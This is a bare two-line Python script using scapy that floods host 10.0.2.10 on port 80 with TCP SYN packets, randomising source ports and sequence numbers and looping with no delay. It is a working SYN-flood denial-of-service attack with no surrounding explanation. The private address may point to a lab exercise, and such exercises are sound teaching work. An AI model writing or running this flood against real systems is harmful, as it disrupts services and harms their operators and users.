from scapy.all import IP, TCP, RandShort, RandInt, send
send(IP(dst="10.0.2.10")/TCP(sport=RandShort(), dport=80, flags="S", seq=RandInt()), loop=1, inter=0)